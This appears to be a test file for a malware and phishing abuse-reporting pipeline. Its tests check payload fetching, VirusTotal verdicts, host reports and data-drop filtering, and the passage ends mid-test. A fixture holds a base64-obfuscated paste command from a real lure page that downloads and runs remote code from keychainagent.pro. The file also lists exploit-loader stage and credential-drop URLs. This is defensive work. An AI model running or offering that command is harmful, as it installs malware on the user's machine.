import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { Uint8ArrayReader, Uint8ArrayWriter, ZipWriter } from "@zip.js/zip.js";
import { eq } from "drizzle-orm";

import { SubmissionsEntity } from "../../db/entities/submissions";
import { getDb } from "../../db";
import { useTemporaryDatabase } from "../../db/test_helpers";
import { reportConfirmedWebsiteAbuse } from "../submission_reports";
import type { ExfiltrationBackend } from "../../exfiltration/types";
import { runReportInvestigation, type InvestigationDependencies } from "../../investigation/run";
import { extractPasteCommands } from "../../malware/paste_commands";
import { readInvestigationJobPayload } from "../../investigation/payload";
import { abuseArtifacts, jobs } from "../schema";
import { AbuseRepository } from "../repository";
import { AbuseWorker } from "./";
import { IPHONE_USER_AGENT } from "../../browser/page";
import { CORUNA_LOADER } from "../../malware/coruna_loader.fixture";
import { sha256Hex } from "../../util/hash";
import type { WebsiteHiddenFrame } from "../../website/types";

useTemporaryDatabase();

const originalSecret = process.env.ABUSE_TRACKING_TOKEN_SECRET;
beforeAll(() => { process.env.ABUSE_TRACKING_TOKEN_SECRET = "investigation-test-secret-at-least-32-bytes"; });
afterAll(() => {
	if (originalSecret === undefined) delete process.env.ABUSE_TRACKING_TOKEN_SECRET;
	else process.env.ABUSE_TRACKING_TOKEN_SECRET = originalSecret;
});

// Production case 375628583143477248 (paneo.work).
const PANEO_COMMAND = `echo "https://apps.apple.com/app/paneo-install"; echo 'Y3VybCAtc2ZMIGh0dHBzOi8va2V5Y2hhaW5hZ2VudC5wcm8vd2tzeGdqL3daWkxSOXhZMjlvNCB8IG9zYXNjcmlwdCAtbCBKYXZhU2NyaXB0' | base64 -d | zsh`;
const PAYLOAD_URL = "https://keychainagent.pro/wksxgj/wZZLR9xY29o4";
const PAYLOAD = Buffer.from("var platformDispatcher = this[(function(){ /* obfuscated JXA loader */ })()];");
// A decodable 1×1 PNG: the page report's screenshot evidence.
const SCREENSHOT = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");

async function confirmedCase(id: bigint, finding: Parameters<typeof reportConfirmedWebsiteAbuse>[0]["finding"], url = "https://paneo.work/") {
	await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url } }, dedupeKey: `investigation:${id.toString()}` });
	const report = await reportConfirmedWebsiteAbuse({
		submissionId: id,
		urls: [url],
		analysisText: finding.finding === "malware" ? "The page distributes malware." : "The page collects account credentials.",
		reporter: {},
		finding,
		pasteCommands: finding.finding === "malware" ? extractPasteCommands(PANEO_COMMAND) : [],
		screenshots: [{ filename: "website.png", png: SCREENSHOT }],
	});
	const job = (await getDb()).select().from(jobs).where(eq(jobs.reportId, report.reportId)).get()!;
	return { report, job };
}

function jobsOf(reportId: bigint) {
	return getDb().then((db) => db.select().from(jobs).where(eq(jobs.reportId, reportId)).all());
}

/** Investigation dependencies that never touch the network; uploads are recorded. */
function offline(overrides: Partial<InvestigationDependencies> = {}) {
	const fetched: Array<{ url: string; userAgent: string }> = [];
	const deps: Partial<InvestigationDependencies> = {
		fetchPayload: async (url, userAgent) => {
			fetched.push({ url, userAgent });
			return { url, finalUrl: url, body: PAYLOAD, contentType: "application/octet-stream", fileName: "wZZLR9xY29o4.js" };
		},
		pipelineConfig: () => ({ storeRoot: undefined, malwareBazaarAuthKey: undefined, virusTotalApiKey: "vt-key", uploadPermitted: new Set(["virustotal" as const]), retentionMs: 86_400_000 }),
		investigateSample: async (sample) => ({
			sha256: "e23507e03916279372baa4f0c314fb3df5d78d741eeb7df25f43fe33ae50d9c5",
			action: { action: "upload", providers: ["virustotal"] },
			uploads: [{ provider: "virustotal", state: "submitted", analysisId: `analysis-${sample.bytes.byteLength}` }],
		}),
		awaitVerdict: async () => ({ provider: "virustotal", state: "known", verdict: "malicious" }),
		lookupVirusTotalUrl: async () => ({ provider: "virustotal_url", state: "not_found" }),
		submitVirusTotalUrl: async () => ({ state: "failed", reason: "offline test" }),
		loadPopularDomains: async () => new Set(),
		enrich: async (backend) => backend,
		now: () => new Date("2026-11-02T20:00:00.000Z"),
		...overrides,
	};
	return { deps, fetched };
}

function workerWith(deps: Partial<InvestigationDependencies>, owner: string) {
	return new AbuseWorker({ owner, investigateReport: (params) => runReportInvestigation(params, deps) });
}

describe("pre-report investigation", () => {
	test("a malware page's payload is fetched, judged, reported at its host, and only then is the page's report resolved", async () => {
		const submissionId = 501n;
		const { report, job } = await confirmedCase(submissionId, { finding: "malware" });
		expect(job).toMatchObject({ jobType: "investigate_report" });
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("investigating");
		expect((await jobsOf(report.reportId)).map((item) => item.jobType)).toEqual(["investigate_report"]);

		const { deps, fetched } = offline();
		expect(await workerWith(deps, "investigation-malware").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		// The command is fetched with the downloader the command itself uses.
		// The command pipes curl into osascript: the host answers curl's User-Agent.
		expect(fetched).toEqual([{ url: PAYLOAD_URL, userAgent: "curl/8.7.1" }]);

		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.allegationCategory).toBe("malware");
		expect(released?.description).toContain("We downloaded the payload from https://keychainagent.pro/wksxgj/wZZLR9xY29o4 as the command does");
		expect(released?.description).not.toContain("| zsh");
		expect(released?.description).toContain("SHA-256 e23507e03916279372baa4f0c314fb3df5d78d741eeb7df25f43fe33ae50d9c5");
		expect(released?.description).toContain("VirusTotal classifies this file as malicious: https://www.virustotal.com/gui/file/e23507e03916279372baa4f0c314fb3df5d78d741eeb7df25f43fe33ae50d9c5");
		expect((await jobsOf(report.reportId)).map((item) => item.jobType).sort()).toEqual(["investigate_report", "resolve_report"]);
		const evidence = (await getDb()).select().from(abuseArtifacts).where(eq(abuseArtifacts.reportId, report.reportId)).all();
		expect(evidence.map((artifact) => artifact.name)).toContain("payload-e23507e039162793.json");

		// The payload host has its own malware report on the same case.
		const reports = await AbuseRepository.listReportsForSubmission(submissionId);
		const hostReport = reports.find((item) => item.id !== report.reportId)!;
		// Cloudflare's reviewer must send the downloader's User-Agent: the host answers a browser with 404.
		expect(hostReport).toMatchObject({ allegationCategory: "malware", status: "accepted", reportedUserAgent: "curl/8.7.1" });
		expect(hostReport.description).toContain(`tells visitors to paste a command into their terminal, and that command downloads and runs code from ${PAYLOAD_URL}`);
		expect(hostReport.description).toContain(`request the URL with the User-Agent "curl/8.7.1", for example: curl -A "curl/8.7.1"`);
		expect(hostReport.description).toContain("Command shown on the page (defanged): ");
		expect(hostReport.description).toContain("[pipe] base64 -d [pipe] zsh");
		expect(hostReport.description).not.toContain("| zsh");
		// The lure page's screenshot travels with the host report; image-only forms (Eranet) require it.
		const hostEvidence = (await AbuseRepository.getReportInput(hostReport.id))!.evidenceArtifacts;
		expect(hostEvidence.map((artifact) => [artifact.name, artifact.mimeType])).toEqual([
			["malware-payload-evidence.json", "application/json"],
			["lure-page.png", "image/png"],
		]);
		expect((await AbuseRepository.listTargets(hostReport.id)).map((target) => [target.normalizedTarget, target.observedUrls])).toEqual([["keychainagent.pro", [PAYLOAD_URL]]]);

		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: {
			status: "completed",
			backendCount: 0,
			payloads: [{ url: PAYLOAD_URL, sha256: "e23507e03916279372baa4f0c314fb3df5d78d741eeb7df25f43fe33ae50d9c5", sizeBytes: PAYLOAD.byteLength, verdict: "virustotal: malicious" }],
		} } });
	});

	test("a retry after a crash between the host report and the release neither duplicates nor double-releases", async () => {
		const submissionId = 502n;
		const { report } = await confirmedCase(submissionId, { finding: "malware" });
		const params = { reportId: report.reportId, payload: readInvestigationJobPayload((await jobsOf(report.reportId))[0]!.payload), reporter: {} };
		// The first attempt reports the payload host, then the browser service fails before the release.
		const crashing = offline({ reportRedirectors: async () => { throw new Error("Expected 101 status code"); } });
		await expect(runReportInvestigation(params, crashing.deps)).rejects.toThrow("Expected 101");
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(2);
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("investigating");

		// The retry downloads again later, from the host's next rotated path, and finds the same host report.
		const retry = offline({
			now: () => new Date("2026-11-02T20:05:00.000Z"),
			fetchPayload: async (url) => ({ url, finalUrl: `${url}-rotated`, body: PAYLOAD }),
		});
		await runReportInvestigation(params, retry.deps);
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(2);
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("accepted");

		// A replay of an already released report does nothing at all.
		await runReportInvestigation(params, retry.deps);
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(2);
		expect((await jobsOf(report.reportId)).filter((item) => item.jobType === "resolve_report")).toHaveLength(1);
	});

	test("a payload host that refuses the download is recorded, and the page is still reported", async () => {
		const submissionId = 503n;
		const { report } = await confirmedCase(submissionId, { finding: "malware" });
		const { deps } = offline({ fetchPayload: async () => { throw new Error("The payload host answered HTTP 404."); } });
		await workerWith(deps, "investigation-refused").processOne({ jobTypes: ["investigate_report"] });
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.description).toContain("refused the download during our check (The payload host answered HTTP 404.)");
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(1);
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "completed", payloads: [{ url: PAYLOAD_URL, error: "The payload host answered HTTP 404." }] } } });
	});

	test("the visit's data drops are reported at their own hosts, naming the page's brand, and named in the page's report", async () => {
		const submissionId = 505n;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: "https://phish.example.com/" } }, dedupeKey: `investigation:${submissionId}` });
		const drop: ExfiltrationBackend = { kind: "domain", key: "domain:collector.example.net", endpointUrl: "https://collector.example.net/x", hostname: "collector.example.net", method: "POST", matchedCanaries: ["email"], request: { timestamp: "2026-11-15T10:00:01.000Z", method: "POST", url: "https://collector.example.net/x", postData: "email=probe" } };
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: ["https://phish.example.com/"],
			analysisText: "The page collects account credentials.",
			reporter: {},
			finding: { finding: "phishing", phishingBasis: "credential_theft" },
			legalBrandUrl: "https://accounts.google.com/",
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			visitCapture: { canaries: { marker: "m", email: "probe", password: "p", phone: "1", cardNumber: "4", oneTimeCode: "1" }, requests: [drop.request], backends: [drop] },
		});
		const reported: Array<{ backend: ExfiltrationBackend; observedAt: Date; screenshot?: Buffer; legalBrandUrl?: string }> = [];
		const { deps } = offline({
			enrich: async (backend) => ({ ...backend, method: "POST" }),
			reportBackend: async (params) => { reported.push({ backend: params.backend, observedAt: params.observedAt, ...(params.pageScreenshot ? { screenshot: params.pageScreenshot.buffer } : {}), ...(params.legalBrandUrl ? { legalBrandUrl: params.legalBrandUrl } : {}) }); return { reportId: 9_999n, created: true } as never; },
		});
		await workerWith(deps, "investigation-drops").processOne({ jobTypes: ["investigate_report"] });
		// The backend's report carries the page's own screenshot (Squarespace's form requires one) and its brand (Tucows' does).
		expect(reported).toEqual([{ backend: expect.objectContaining({ key: "domain:collector.example.net" }), observedAt: new Date("2026-11-15T10:00:01.000Z"), screenshot: expect.any(Buffer), legalBrandUrl: "https://accounts.google.com/" }]);
		expect(reported[0]!.screenshot!.equals(SCREENSHOT)).toBeTrue();
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.description).toContain("In our visit with synthetic data, the site sent what was entered to: collector.example.net.");
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "completed", backendCount: 1 } } });
	});

	test("shared third-party services (Stripe, PayPal, Customer.io, Sentry, hCaptcha) and Tranco top-ranked hosts are never reported as data drops", async () => {
		// Regression for case 387671090689743857 (Customer.io CDP) and case 388188036476702722 (api.stripe.com, r.stripe.com).
		const submissionId = 508n;
		const page = "https://www.kitcasino.com/de/register";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: page } }, dedupeKey: `investigation:${submissionId}` });
		const backend = (url: string, kind: ExfiltrationBackend["kind"] = "domain"): ExfiltrationBackend => {
			const { hostname } = new URL(url);
			return { kind, key: `${kind}:${hostname}`, endpointUrl: url, hostname, method: "POST", matchedCanaries: ["email"], request: { timestamp: "2026-11-15T10:00:01.000Z", method: "POST", url, postData: "email=probe" } };
		};
		const drops = [
			backend("https://kitcasino.com/api/users"),
			backend("https://cdp-eu.customer.io/v1/i"),
			backend("https://api.stripe.com/v1/payment_intents/pi_123/confirm"),
			backend("https://r.stripe.com/b"),
			backend("https://api-m.paypal.com/v2/checkout/orders"),
			backend("https://o123.ingest.sentry.io/api/1/envelope/"),
			backend("https://api.hcaptcha.com/checkcaptcha"),
			backend("https://graph.facebook.com/v19.0/events"),
			backend("https://discord.com/api/v9/auth/login"),
			backend("https://collector.example.net/x"),
		];
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [page],
			analysisText: "The page collects account credentials.",
			reporter: {},
			finding: { finding: "phishing", phishingBasis: "credential_theft" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			visitCapture: { canaries: { marker: "m", email: "probe", password: "p", phone: "1", cardNumber: "4", oneTimeCode: "1" }, requests: drops.map((drop) => drop.request), backends: drops },
		});
		const reported: string[] = [];
		const { deps } = offline({
			loadPopularDomains: async () => new Set(["facebook.com", "discord.com", "stripe.com"]),
			reportBackend: async (params) => { reported.push(params.backend.key); return { reportId: 9_999n, created: true } as never; },
		});
		await workerWith(deps, "investigation-unreported-drops").processOne({ jobTypes: ["investigate_report"] });
		// A kit at www.kitcasino.com may keep its drop on another host of its domain at another hoster: that host and the attacker collector are reported.
		expect(reported).toEqual(["domain:kitcasino.com", "domain:collector.example.net"]);
		const skipped = (await AbuseRepository.listEvents(report.reportId)).filter((event) => event.eventType === "data_drop.skipped").map((event) => event.data);
		expect(skipped).toEqual([
			{ submissionId: "508", host: "cdp-eu.customer.io", url: "https://cdp-eu.customer.io/v1/i", reason: "an analytics service (Customer.io) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "api.stripe.com", url: "https://api.stripe.com/v1/payment_intents/pi_123/confirm", reason: "a payment processor (Stripe) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "r.stripe.com", url: "https://r.stripe.com/b", reason: "a payment processor (Stripe) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "api-m.paypal.com", url: "https://api-m.paypal.com/v2/checkout/orders", reason: "a payment processor (PayPal) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "o123.ingest.sentry.io", url: "https://o123.ingest.sentry.io/api/1/envelope/", reason: "a telemetry service (Sentry) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "api.hcaptcha.com", url: "https://api.hcaptcha.com/checkcaptcha", reason: "a bot-protection service (hCaptcha) the site uses: its registrar and hosting do not take down one customer's account" },
			{ submissionId: "508", host: "graph.facebook.com", url: "https://graph.facebook.com/v19.0/events", reason: "a well-known site (Tranco top list), not the site operator's own collector" },
			{ submissionId: "508", host: "discord.com", url: "https://discord.com/api/v9/auth/login", reason: "a well-known site (Tranco top list), not the site operator's own collector" },
		]);
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.description).not.toContain("api.stripe.com");
		expect(released?.description).not.toContain("r.stripe.com");
		expect(released?.description).not.toContain("graph.facebook.com");
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "completed", backendCount: 2 } } });
	});

	test("multi-tenant drop platforms (path-tenant and subdomain-tenant), Telegram bots, and Discord webhooks remain reportable even when their parent domains are in Tranco", async () => {
		const submissionId = 510n;
		const page = "https://kit-drops.example.com/login";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: page } }, dedupeKey: `investigation:${submissionId}` });
		const backend = (url: string, kind: ExfiltrationBackend["kind"] = "domain"): ExfiltrationBackend => {
			const { hostname } = new URL(url);
			return { kind, key: `${kind}:${hostname}`, endpointUrl: url, hostname, method: "POST", matchedCanaries: ["email"], request: { timestamp: "2026-11-15T10:00:01.000Z", method: "POST", url, postData: "email=probe" } };
		};
		const drops = [
			backend("https://formspree.io/f/xkgw"),
			backend("https://webhook.site/2f1c-token"),
			backend("https://hooks.zapier.com/hooks/catch/12345/abcdef/"),
			backend("https://kit-drop-default-rtdb.firebaseio.com/loot.json"),
			backend("https://eo123.m.pipedream.net/collect"),
			backend("https://evil-kit.workers.dev/collect"),
			{ ...backend("https://api.telegram.org/bot8123456789:AAH-kit/sendMessage", "telegram_bot"), key: "telegram-token:8123456789:AAH-kit", telegram: { token: "8123456789:AAH-kit" } },
			{ ...backend("https://discord.com/api/webhooks/987654/secret-token", "discord_webhook"), key: "discord-webhook:987654", discord: { webhookId: "987654", token: "secret-token" } },
		];
		await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [page],
			analysisText: "The page collects account credentials.",
			reporter: {},
			finding: { finding: "phishing", phishingBasis: "credential_theft" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			visitCapture: { canaries: { marker: "m", email: "probe", password: "p", phone: "1", cardNumber: "4", oneTimeCode: "1" }, requests: drops.map((drop) => drop.request), backends: drops },
		});
		const reported: string[] = [];
		const { deps } = offline({
			loadPopularDomains: async () => new Set(["formspree.io", "webhook.site", "zapier.com", "firebaseio.com", "pipedream.net", "workers.dev", "telegram.org", "discord.com"]),
			reportBackend: async (params) => { reported.push(params.backend.key); return { reportId: 9_999n, created: true } as never; },
		});
		await workerWith(deps, "investigation-tenant-drops").processOne({ jobTypes: ["investigate_report"] });
		expect(reported).toEqual([
			"domain:formspree.io",
			"domain:webhook.site",
			"domain:hooks.zapier.com",
			"domain:kit-drop-default-rtdb.firebaseio.com",
			"domain:eo123.m.pipedream.net",
			"domain:evil-kit.workers.dev",
			"telegram-token:8123456789:AAH-kit",
			"discord-webhook:987654",
		]);
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "completed", backendCount: 8 } } });
	});

	test("a Tranco load failure fails closed and retries the investigation instead of reporting an unchecked domain drop", async () => {
		const submissionId = 511n;
		const page = "https://phish-tranco-down.example.com/";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: page } }, dedupeKey: `investigation:${submissionId}` });
		const unknown: ExfiltrationBackend = { kind: "domain", key: "domain:api.example-big-brand.com", endpointUrl: "https://api.example-big-brand.com/collect", hostname: "api.example-big-brand.com", method: "POST", matchedCanaries: ["email"], request: { timestamp: "2026-11-15T10:00:01.000Z", method: "POST", url: "https://api.example-big-brand.com/collect", postData: "email=probe" } };
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [page],
			analysisText: "The page collects credentials.",
			reporter: {},
			finding: { finding: "phishing", phishingBasis: "credential_theft" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			visitCapture: { canaries: { marker: "m", email: "probe", password: "p", phone: "1", cardNumber: "4", oneTimeCode: "1" }, requests: [unknown.request], backends: [unknown] },
		});
		const reported: string[] = [];
		const { deps } = offline({
			loadPopularDomains: async () => { throw new Error("Tranco unavailable"); },
			reportBackend: async (params) => { reported.push(params.backend.key); return { reportId: 9_999n, created: true } as never; },
		});
		await workerWith(deps, "investigation-tranco-down").processOne({ jobTypes: ["investigate_report"] });
		expect(reported).toEqual([]);
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("investigating");
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "queued", lastError: "Tranco unavailable" } } });
	});

	test("curated third-party services like Stripe are skipped offline even if Tranco is unavailable", async () => {
		const submissionId = 512n;
		const page = "https://phish-stripe-offline.example.com/";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: page } }, dedupeKey: `investigation:${submissionId}` });
		const stripe: ExfiltrationBackend = { kind: "domain", key: "domain:api.stripe.com", endpointUrl: "https://api.stripe.com/v1/payment_intents/pi_1/confirm", hostname: "api.stripe.com", method: "POST", matchedCanaries: ["email"], request: { timestamp: "2026-11-15T10:00:01.000Z", method: "POST", url: "https://api.stripe.com/v1/payment_intents/pi_1/confirm", postData: "email=probe" } };
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [page],
			analysisText: "The page collects payment details.",
			reporter: {},
			finding: { finding: "phishing", phishingBasis: "payment_fraud" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			visitCapture: { canaries: { marker: "m", email: "probe", password: "p", phone: "1", cardNumber: "4", oneTimeCode: "1" }, requests: [stripe.request], backends: [stripe] },
		});
		let trancoLoads = 0;
		const { deps } = offline({
			loadPopularDomains: async () => { trancoLoads++; throw new Error("Tranco unavailable"); },
		});
		await workerWith(deps, "investigation-stripe-offline").processOne({ jobTypes: ["investigate_report"] });
		expect(trancoLoads).toBe(0);
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(1);
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("accepted");
	});

	test("a browser-service failure retries the whole investigation and keeps the report held", async () => {
		const submissionId = 506n;
		const { report, job } = await confirmedCase(submissionId, { finding: "phishing", phishingBasis: "credential_theft" }, "https://phish.example.com/");
		const { deps } = offline({ reportRedirectors: async () => { throw new Error("Expected 101 status code"); } });
		await workerWith(deps, "investigation-infra").processOne({ jobTypes: ["investigate_report"] });
		expect((await getDb()).select().from(jobs).where(eq(jobs.id, job.id)).get()).toMatchObject({ status: "queued", retryCount: 1 });
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("investigating");
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "queued", lastError: "Expected 101 status code" } } });
	});

	test("retry exhaustion releases the report without evidence instead of holding it forever", async () => {
		const submissionId = 507n;
		const { report, job } = await confirmedCase(submissionId, { finding: "phishing", phishingBasis: "credential_theft" }, "https://phish.example.com/");
		(await getDb()).update(jobs).set({ retryCount: 8 }).where(eq(jobs.id, job.id)).run();
		const { deps } = offline({ reportRedirectors: async () => { throw new Error("browser unavailable"); } });
		await workerWith(deps, "investigation-exhausted-retries").processOne({ jobTypes: ["investigate_report"] });
		expect((await getDb()).select().from(jobs).where(eq(jobs.id, job.id)).get()).toMatchObject({ status: "failed", lastError: "browser unavailable" });
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("accepted");
		expect((await jobsOf(report.reportId)).map((item) => item.jobType).sort()).toEqual(["investigate_report", "resolve_report"]);
		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "failed", lastError: "browser unavailable" } } });
	});

	test("an investigation that outlives the external lane deadline is not cut off", async () => {
		const submissionId = 509n;
		const { job } = await confirmedCase(submissionId, { finding: "phishing", phishingBasis: "credential_theft" }, "https://phish.example.com/");
		let finished = false;
		const { deps } = offline({ reportRedirectors: async () => { await new Promise((resolve) => setTimeout(resolve, 1_600)); finished = true; return []; } });
		const worker = new AbuseWorker({ owner: "investigation-long", externalJobTimeoutMs: 1_000, investigateReport: (params) => runReportInvestigation(params, deps) });
		await worker.processOne({ jobTypes: ["investigate_report"] });
		expect(finished).toBeTrue();
		expect((await getDb()).select().from(jobs).where(eq(jobs.id, job.id)).get()?.status).toBe("completed");
	}, 20_000);
});

describe("drive-by exploit investigation", () => {
	// ktrced.top frames the loader of 92haoyun.icu (production case 377486973465530391).
	const PAGE = "https://ktrced.top/";
	const FRAME = "https://ktrced.top/gooll/gooll.html";
	const REMOTE_STAGE = "https://92haoyun.icu/pe/0cb19f768eb8cd92.js";
	const LOCAL_STAGE = "https://ktrced.top/pe_main.js";
	const LOOT = "https://92haoyun.icu/coruna-loot";
	const REMOTE_LOOT = "https://coruna-drop.top/coruna-loot";
	const LOCAL_DROP = "https://ktrced.top/logs";

	function hiddenFrame(): WebsiteHiddenFrame {
		return {
			ref: "frame1",
			url: FRAME,
			hiddenBy: "0×0 size",
			sha256: "f".repeat(64),
			size: CORUNA_LOADER.length,
			source: CORUNA_LOADER,
			resources: [],
			sentRequests: [{ url: LOOT, method: "POST", body: '{"cmd":"bridge_status"}' }],
			signals: {
				platformGate: ["iPhone OS", "CPU OS"],
				runsFetchedCode: true,
				stageUrls: [REMOTE_STAGE, LOCAL_STAGE],
				dataUploads: [
					{ url: LOOT, data: ["keychain", "wallet"], observed: true },
					{ url: LOCAL_DROP, data: ["passwords"], observed: false },
				],
			},
			userAgent: IPHONE_USER_AGENT,
		};
	}

	test("the loader's stages are fetched as the iPhone it attacks, and another host's stage and data drop get linked reports", async () => {
		const submissionId = 520n;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const frame = hiddenFrame();
		frame.sentRequests = [{ url: REMOTE_LOOT, method: "POST", body: '{"cmd":"bridge_status"}' }];
		frame.signals.dataUploads = [
			{ url: REMOTE_LOOT, data: ["keychain", "wallet"], observed: true },
			{ url: LOCAL_DROP, data: ["passwords"], observed: false },
		];
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE],
			analysisText: "The page attacks its visitors' devices without any action from them.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			hiddenFrame: frame,
		});
		const payload = readInvestigationJobPayload((await jobsOf(report.reportId))[0]!.payload);
		expect(payload.exploitLoader).toEqual({ frameUrl: FRAME, userAgent: IPHONE_USER_AGENT, stageUrls: [REMOTE_STAGE, LOCAL_STAGE], dataUploads: frame.signals.dataUploads });
		// The page's own report carries the frame's source for the provider to check.
		const pageEvidence = (await AbuseRepository.getReportInput(report.reportId))!.evidenceArtifacts;
		expect(pageEvidence.map((artifact) => [artifact.name, artifact.mimeType])).toEqual([["website.png", "image/png"], [`hidden-frame-${"f".repeat(16)}.json`, "application/json"]]);
		const frameEvidence = JSON.parse(Buffer.from(pageEvidence[1]!.blob).toString("utf8"));
		expect(frameEvidence).toMatchObject({ url: FRAME, hiddenBy: "0×0 size", source: CORUNA_LOADER, userAgent: IPHONE_USER_AGENT });
		expect(frameEvidence.ref).toBeUndefined();

		const { deps, fetched } = offline();
		expect(await workerWith(deps, "investigation-drive-by").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		expect(fetched).toEqual([{ url: REMOTE_STAGE, userAgent: IPHONE_USER_AGENT }, { url: LOCAL_STAGE, userAgent: IPHONE_USER_AGENT }]);
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.description).toContain("We downloaded the exploit loader's file https://92haoyun.icu/pe/0cb19f768eb8cd92.js as the browser it attacks would");
		expect(released?.description).toContain("We downloaded the exploit loader's file https://ktrced.top/pe_main.js as the browser it attacks would");

		// Only distinct remote hosts get their own reports: the page's own stage and drop stay on the page's report.
		const linked = (await AbuseRepository.listReportsForSubmission(submissionId)).filter((item) => item.id !== report.reportId);
		const targets = await Promise.all(linked.map(async (item) => ({ item, targets: await AbuseRepository.listTargets(item.id) })));
		const stageReport = targets.find(({ item }) => item.description.startsWith("This host serves malware"))!;
		expect(stageReport.item).toMatchObject({ allegationCategory: "malware", reportedUserAgent: IPHONE_USER_AGENT });
		expect(stageReport.item.description).toContain(`runs an exploit loader in a frame no visitor can see (https://ktrced.top/gooll/gooll.html), and that loader downloads this file from ${REMOTE_STAGE}`);
		expect(stageReport.targets.map((target) => [target.normalizedTarget, target.observedUrls])).toEqual([["92haoyun.icu", [REMOTE_STAGE]]]);
		const dropReport = targets.find(({ item }) => item.description.startsWith("This host receives data stolen"))!;
		expect(dropReport.item.allegationCategory).toBe("malware");
		expect(dropReport.item.description).toContain(`sends keychain, wallet data from the device to ${REMOTE_LOOT}`);
		expect(dropReport.item.description).toContain("Our capture saw the loader send a request to this endpoint.");
		expect(dropReport.targets.map((target) => [target.normalizedTarget, target.observedUrls])).toEqual([["coruna-drop.top", [REMOTE_LOOT]]]);
		const dropEvidence = (await AbuseRepository.getReportInput(dropReport.item.id))!.evidenceArtifacts;
		expect(dropEvidence.map((artifact) => artifact.name)).toEqual(["malware-data-drop-evidence.json", "lure-page.png"]);
		expect(linked).toHaveLength(2);

		expect((await SubmissionsEntity.get(submissionId))?.data).toMatchObject({ website: { investigation: { status: "completed", backendCount: 0 } } });
	});

	test("a remote stage host that also serves as the data drop gets one deduplicated linked report instead of two", async () => {
		const submissionId = 521n;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE],
			analysisText: "The page attacks its visitors' devices without any action from them.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			hiddenFrame: hiddenFrame(),
		});
		const { deps } = offline();
		expect(await workerWith(deps, "investigation-drive-by-dedupe").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();
		const linked = (await AbuseRepository.listReportsForSubmission(submissionId)).filter((item) => item.id !== report.reportId);
		expect(linked).toHaveLength(1);
		expect((await AbuseRepository.listTargets(linked[0]!.id)).map((t) => t.normalizedTarget)).toEqual(["92haoyun.icu"]);
	});

	test("a hidden frame's upload to a third-party service or Tranco top-ranked site is skipped as a data drop", async () => {
		const submissionId = 522n;
